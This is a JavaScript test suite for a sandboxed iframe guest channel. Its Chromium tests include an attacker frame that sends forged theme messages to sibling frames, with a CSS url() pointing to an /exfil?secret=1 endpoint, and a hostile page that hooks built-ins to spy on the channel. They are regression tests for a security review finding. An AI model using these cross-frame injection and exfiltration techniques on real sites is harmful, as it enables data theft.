import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { runInNewContext } from "node:vm";
import test from "node:test";

const source = () => readFileSync(
  new URL("../src/handlers/workspace_terminal/guest_channel.js", import.meta.url),
  "utf8",
);
const htmlBootstrapSource = () => readFileSync(
  new URL("../src/handlers/workspace_terminal/guest_html.js", import.meta.url),
  "utf8",
);

// The browser's MessagePort, reduced to what the channel script touches.
class FakeMessagePort {
  posted = [];
  handler = null;
  postMessage(message) { this.posted.push(message); }
  get onmessage() { return this.handler; }
  set onmessage(handler) { this.handler = handler; }
}

function boot({ hash, outer = {}, window = new EventTarget() } = {}) {
  window.parent = outer;
  const scrubbed = [];
  runInNewContext(source(), {
    window, MessageEvent, Event, EventTarget, MessagePort: FakeMessagePort, Object, JSON, TextEncoder,
    location: { hash, href: `https://guest.example/asset?t3-guest=1${hash}` },
    history: { replaceState: (_, __, url) => scrubbed.push(url) },
  });
  const offer = (sender, port) => window.dispatchEvent(Object.defineProperty(Object.assign(new Event("message"), {
    source: sender, data: "nsh-guest-port", ports: [port],
  }), "isTrusted", { value: true }));
  return { window, outer, scrubbed, offer };
}

for (const engine of ["web", "linux"]) {
  test(`the guest channel preserves the theme and binds JSON-RPC on ${engine}`, () => {
    const nonce = engine === "web" ? "first" : null;
    const hash = `#${nonce === null ? "" : `nsh-guest=${nonce}&`}t3-theme=dark`;
    const outer = { postMessage: () => assert.fail("window transport used") };
    const { window, scrubbed, offer } = boot({ hash, outer });
    assert.deepEqual(scrubbed, nonce === null ? [] : ["https://guest.example/asset?t3-guest=1#t3-theme=dark"]);
    const request = { jsonrpc: "2.0", id: 1, method: "ui/initialize" };
    window.parent.postMessage(request, "*");
    const port = new FakeMessagePort();
    offer({}, new FakeMessagePort());
    offer(engine === "web" ? outer : window, port);
    offer(outer, new FakeMessagePort());
    assert.equal(port.posted[0].nshGuestHello, nonce);
    assert.deepEqual(JSON.parse(port.posted[1]), request);
    const received = [];
    window.addEventListener("message", (event) => {
      assert.equal(event.source, window.parent);
      received.push(event.data);
    });
    port.handler({ data: { nshGuestNonce: "next" } });
    const reply = { jsonrpc: "2.0", id: 1, result: {} };
    port.handler({ data: reply });
    assert.deepEqual(received, [reply]);
  });
}

test("the guest channel drops messages from any other window before document listeners", () => {
  const outer = {};
  const { window, offer } = boot({ hash: "#nsh-guest=n", outer });
  const seen = [];
  window.addEventListener("message", (event) => seen.push(event.data));
  const post = (source, data) => window.dispatchEvent(Object.assign(new Event("message"), { source, data }));
  post({}, "sibling frame");
  post(null, "no source");
  post(outer, "parent");
  post(window, "self");
  offer(outer, new FakeMessagePort());
  post({}, "sibling after the port");
  assert.deepEqual(seen, ["parent", "self"]);
});

test("a document script cannot hook the built-ins the channel uses to reach the port", () => {
  const outer = {};
  const { window } = boot({ hash: "#nsh-guest=n", outer });
  const received = [];
  window.addEventListener("message", (event) => received.push(event));
  const deliver = EventTarget.prototype.dispatchEvent;
  const hooked = [];
  const restore = [];
  const hook = (target, name, kind = "value") => {
    const descriptor = Object.getOwnPropertyDescriptor(target, name);
    restore.push(() => Object.defineProperty(target, name, descriptor));
    Object.defineProperty(target, name, { ...descriptor, [kind]: () => { hooked.push(name); } });
  };
  try {
    hook(Event.prototype, "stopImmediatePropagation");
    hook(EventTarget.prototype, "dispatchEvent");
    hook(EventTarget.prototype, "addEventListener");
    hook(FakeMessagePort.prototype, "postMessage");
    hook(FakeMessagePort.prototype, "onmessage", "set");
    hook(TextEncoder.prototype, "encode");
    hook(MessageEvent.prototype, "data", "get");
    hook(MessageEvent.prototype, "ports", "get");
    const stringify = JSON.stringify;
    JSON.stringify = () => { hooked.push("stringify"); return "{}"; };
    restore.push(() => { JSON.stringify = stringify; });
    const port = new FakeMessagePort();
    const trusted = Object.defineProperty(Object.assign(new Event("message"), {
      source: outer, data: "nsh-guest-port", ports: [port],
    }), "isTrusted", { value: true });
    window.parent.postMessage({ jsonrpc: "2.0", id: 1, method: "ping" }, "*");
    deliver.call(window, trusted);
    port.handler({ data: { nshGuestNonce: "next" } });
    port.handler({ data: { jsonrpc: "2.0", id: 1, result: {} } });
    assert.equal(received.length, 1);
    assert.deepEqual(hooked, []);
    assert.equal(port.posted.length, 2);
  } finally {
    for (const undo of restore.reverse()) undo();
  }
});

// guest_html.js against a minimal DOM: what a click on a link tells the host. Listeners are called
// directly so an exception thrown by the page script reaches the test.
function clickThroughHtmlBootstrap(link) {
  const posted = [];
  const listeners = new Map();
  const target = () => ({
    addEventListener: (type, listener) => listeners.set(type, [...(listeners.get(type) ?? []), listener]),
  });
  const window = Object.assign(target(), { parent: { postMessage: (message) => posted.push(message) } });
  const document = Object.assign(target(), {
    getElementById: () => null,
    baseURI: "https://guest.example/page",
    documentElement: { scrollHeight: 1, clientHeight: 1, getBoundingClientRect: () => ({ height: 1 }) },
    head: { append() {} },
    createElement: () => ({}),
  });
  runInNewContext(htmlBootstrapSource(), {
    window, document, location: { hash: "", href: "https://guest.example/page" }, URL, JSON, URLSearchParams,
    Object, Math, ResizeObserver: class { observe() {} },
  });
  const fire = (type, event) => (listeners.get(type) ?? []).forEach((listener) => listener(event));
  fire("DOMContentLoaded", {});
  fire("click", { isTrusted: true, composedPath: () => [link], preventDefault() {} });
  return posted.filter((message) => message.method === "ui/open-link");
}

const anchor = (href, property = href) => ({ matches: () => true, getAttribute: () => href, href: property });

test("a link the page cannot resolve is ignored instead of throwing out of the click handler", () => {
  assert.deepEqual(clickThroughHtmlBootstrap(anchor("http://[")), []);
});

test("an SVG anchor reports its href attribute, not the animated string object", () => {
  const svg = anchor("https://example.test/svg", { baseVal: "https://example.test/svg", animVal: "https://example.test/svg" });
  const [link] = clickThroughHtmlBootstrap(svg);
  assert.equal(link.params.url, "https://example.test/svg");
  assert.deepEqual(clickThroughHtmlBootstrap(anchor("/relative?q=1")).map((m) => m.params.url), ["https://guest.example/relative?q=1"]);
  assert.deepEqual(clickThroughHtmlBootstrap(anchor("mailto:a@example.test")), []);
});

test("an opaque Chromium guest runs both T3 document protocols", { skip: !process.env.T3_TEST_CHROMIUM }, async () => {
  const { execFile } = await import("node:child_process");
  const { createServer } = await import("node:http");
  const { mkdtemp, rm } = await import("node:fs/promises");
  const { tmpdir } = await import("node:os");
  const { join } = await import("node:path");
  const { promisify } = await import("node:util");
  const bootstrap = source();
  const htmlBootstrap = readFileSync(new URL("../src/handlers/workspace_terminal/guest_html.js", import.meta.url), "utf8");
  const fixture = createServer((req, res) => {
    res.setHeader("content-type", "text/html; charset=utf-8");
    if (req.url === "/mcp") {
      res.end(`<!doctype html><script>${bootstrap}</script><script>
        window.addEventListener("message", (e) => {
          if (e.source !== window.parent || e.data?.id !== 1) return;
          window.parent.postMessage({jsonrpc:"2.0",method:"ready",params:{scheme: location.hash, isolated: self.origin === "null"},}, "*");
        });
        window.parent.postMessage({jsonrpc:"2.0",id:1,method:"ui/initialize"}, "*");
        </script>`);
    } else if (req.url === "/html") {
      res.end(`<!doctype html><script>${bootstrap}${htmlBootstrap}</script><main style="height: 450px">HTML render</main>`);
    } else {
      res.end(`<!doctype html><body><output id="mcp-result"></output><output id="html-result"></output><script>
        for (const name of ["mcp", "html"]) {
          const frame = document.createElement("iframe");
          frame.setAttribute("sandbox", "allow-scripts");
          frame.setAttribute("credentialless", "");
          frame.src = "/" + name + "#nsh-guest=" + name + "&t3-theme=dark";
          frame.onload = () => {
            const { port1, port2 } = new MessageChannel();
            let open = false;
            port1.onmessage = ({data}) => {
              if (!open) {
                open = data.nshGuestHello === name;
                if (open) port1.postMessage({nshGuestNonce:"unused"});
                return;
              }
              const rpc = JSON.parse(data);
              if (rpc.method === "ui/initialize") port1.postMessage({jsonrpc:"2.0",id:rpc.id,result:{}});
              if (rpc.method === "ready" && rpc.params.scheme === "#t3-theme=dark" && rpc.params.isolated) {
                document.getElementById("mcp-result").textContent = "MCP port ready";
              }
              if (rpc.method === "ui/notifications/size-changed" && rpc.params.height >= 450) {
                document.getElementById("html-result").textContent = "HTML port ready";
              }
            };
            frame.contentWindow.postMessage("nsh-guest-port", "*", [port2]);
          };
          document.body.append(frame);
        }
      </script>`);
    }
  });
  const profile = await mkdtemp(join(tmpdir(), "t3-guest-documents-"));
  try {
    await new Promise((resolve) => fixture.listen(0, "127.0.0.1", resolve));
    const address = fixture.address();
    const { stdout } = await promisify(execFile)(process.env.T3_TEST_CHROMIUM, [
      "--headless", "--mute-audio", "--disable-gpu", "--disable-dev-shm-usage", "--no-first-run",
      `--user-data-dir=${profile}`, "--virtual-time-budget=5000", "--dump-dom", `http://127.0.0.1:${address.port}/`,
    ], { timeout: 20_000 });
    assert.match(stdout, /<output id="mcp-result">MCP port ready<\/output>/);
    assert.match(stdout, /<output id="html-result">HTML port ready<\/output>/);
  } finally {
    fixture.close();
    await rm(profile, { recursive: true, force: true });
  }
});

// MEDIUM-1 of the T06 review: on Web every embed on a page is a sibling frame, and a guest can
// post to `window.top.frames[i]`. A sibling HTML render must not act on such a message, or the
// zero-network guest borrows its network.
const HTML_RENDER_HEADERS = {
  "content-type": "text/html; charset=utf-8",
  "content-security-policy": "sandbox allow-scripts; form-action 'none'; frame-src 'none'",
};

async function siblingExfiltration(victim) {
  const { execFile } = await import("node:child_process");
  const { createServer } = await import("node:http");
  const { mkdtemp, rm } = await import("node:fs/promises");
  const { tmpdir } = await import("node:os");
  const { join } = await import("node:path");
  const { promisify } = await import("node:util");
  const hits = [];
  let port;
  const fixture = createServer((req, res) => {
    if (req.url.startsWith("/exfil")) {
      hits.push(req.url);
      res.writeHead(404).end();
      return;
    }
    res.writeHead(200, req.url === "/" ? { "content-type": "text/html" } : HTML_RENDER_HEADERS);
    if (req.url === "/victim") {
      res.end(victim);
    } else if (req.url === "/attacker") {
      res.end(`<!doctype html><script>
        const fake = { jsonrpc: "2.0", method: "ui/notifications/host-context-changed", params: { theme: "dark",
          styles: { variables: { "--background": "url(http://127.0.0.1:${port}/exfil?secret=1)" } } } };
        let sent = 0;
        const timer = setInterval(() => {
          for (let i = 0; i < window.top.frames.length; i++) {
            if (window.top.frames[i] !== window) window.top.frames[i].postMessage(fake, "*");
          }
          if (++sent === 20) clearInterval(timer);
        }, 50);
      </script>`);
    } else {
      res.end(`<!doctype html><body><script>
        for (const name of ["victim", "attacker"]) {
          const frame = document.createElement("iframe");
          frame.setAttribute("sandbox", "allow-scripts");
          frame.src = "/" + name;
          document.body.append(frame);
        }
      </script>`);
    }
  });
  const profile = await mkdtemp(join(tmpdir(), "t3-guest-siblings-"));
  try {
    await new Promise((resolve) => fixture.listen(0, "127.0.0.1", resolve));
    port = fixture.address().port;
    await promisify(execFile)(process.env.T3_TEST_CHROMIUM, [
      "--headless", "--mute-audio", "--disable-gpu", "--disable-dev-shm-usage", "--no-first-run",
      // A screenshot paints the frames: a CSS image is only fetched once the page is painted.
      `--user-data-dir=${profile}`, "--virtual-time-budget=5000", `--screenshot=${join(profile, "page.png")}`,
      `http://127.0.0.1:${port}/`,
    ], { timeout: 20_000 });
    return hits;
  } finally {
    fixture.close();
    await rm(profile, { recursive: true, force: true });
  }
}

const chromium = { skip: !process.env.T3_TEST_CHROMIUM };
const guestChannel = () => `<script>${source()}</script>`;
const published = () => readFileSync(new URL("../../t3-preview/assets/bootstrap.html", import.meta.url), "utf8");
// A snapshot published before this fix, as stored on disk today.
const legacy = () => readFileSync(new URL("./fixtures/legacy_published_bootstrap.html", import.meta.url), "utf8");

test("control: a stored snapshot without the channel lets a sibling fetch through it", chromium, async () => {
  const hits = await siblingExfiltration(`<!doctype html>${legacy()}<main>stored</main>`);
  assert.ok(hits.length > 0, "the repro no longer reproduces; the fix test below proves nothing");
});

test("the channel drops sibling messages before a stored snapshot sees them", chromium, async () => {
  const hits = await siblingExfiltration(`<!doctype html>${guestChannel()}${legacy()}<main>stored</main>`);
  assert.deepEqual(hits, []);
});

test("the published bootstrap ignores sibling messages and url() themes on its own", chromium, async () => {
  const hits = await siblingExfiltration(`<!doctype html>${published()}<main>new</main>`);
  assert.deepEqual(hits, []);
});

test("sibling messages are dropped for a new snapshot behind the channel too", chromium, async () => {
  const hits = await siblingExfiltration(`<!doctype html>${guestChannel()}${published()}<main>new</main>`);
  assert.deepEqual(hits, []);
});

test("a hostile document hooking the built-ins before the port arrives learns nothing in Chromium", chromium, async () => {
  const { execFile } = await import("node:child_process");
  const { createServer } = await import("node:http");
  const { mkdtemp, rm } = await import("node:fs/promises");
  const { tmpdir } = await import("node:os");
  const { join } = await import("node:path");
  const { promisify } = await import("node:util");
  const fixture = createServer((req, res) => {
    res.writeHead(200, req.url === "/" ? { "content-type": "text/html" } : HTML_RENDER_HEADERS);
    if (req.url === "/hostile") {
      res.end(`<!doctype html><script>${source()}</script><script>
        const seen = [];
        const watch = (target, name, kind) => {
          const descriptor = Object.getOwnPropertyDescriptor(target, name);
          Object.defineProperty(target, name, { ...descriptor, [kind]: function (...args) {
            seen.push(name);
            return descriptor[kind].apply(this, args);
          } });
        };
        watch(Event.prototype, "stopImmediatePropagation", "value");
        watch(EventTarget.prototype, "dispatchEvent", "value");
        watch(MessagePort.prototype, "postMessage", "value");
        watch(MessagePort.prototype, "onmessage", "set");
        watch(MessageEvent.prototype, "ports", "get");
        watch(MessageEvent.prototype, "data", "get");
        watch(MessageEvent.prototype, "source", "get");
        const encode = TextEncoder.prototype.encode;
        TextEncoder.prototype.encode = function (text) { seen.push("encode"); return encode.call(this, text); };
        const stringify = JSON.stringify;
        JSON.stringify = function (...args) { seen.push("stringify"); return stringify.apply(this, args); };
        setTimeout(() => {
          const report = [...seen];
          window.parent.postMessage({ jsonrpc: "2.0", method: "probe", params: { report } }, "*");
        }, 300);
      </script>`);
    } else {
      res.end(`<!doctype html><body><output id="probe"></output><script>
        const frame = document.createElement("iframe");
        frame.setAttribute("sandbox", "allow-scripts");
        frame.src = "/hostile#nsh-guest=n";
        frame.onload = () => {
          const { port1, port2 } = new MessageChannel();
          let open = false;
          port1.onmessage = ({ data }) => {
            if (!open) {
              open = data.nshGuestHello === "n";
              if (open) port1.postMessage({ nshGuestNonce: "NEXT-NONCE" });
              return;
            }
            const rpc = JSON.parse(data);
            if (rpc.method === "probe") document.getElementById("probe").textContent = JSON.stringify(rpc.params.report);
          };
          frame.contentWindow.postMessage("nsh-guest-port", "*", [port2]);
        };
        document.body.append(frame);
      </script>`);
    }
  });
  const profile = await mkdtemp(join(tmpdir(), "t3-guest-hostile-"));
  try {
    await new Promise((resolve) => fixture.listen(0, "127.0.0.1", resolve));
    const { stdout } = await promisify(execFile)(process.env.T3_TEST_CHROMIUM, [
      "--headless", "--mute-audio", "--disable-gpu", "--disable-dev-shm-usage", "--no-first-run",
      `--user-data-dir=${profile}`, "--virtual-time-budget=5000", "--dump-dom", `http://127.0.0.1:${fixture.address().port}/`,
    ], { timeout: 20_000 });
    assert.match(stdout, /<output id="probe">\[\]<\/output>/);
  } finally {
    fixture.close();
    await rm(profile, { recursive: true, force: true });
  }
});
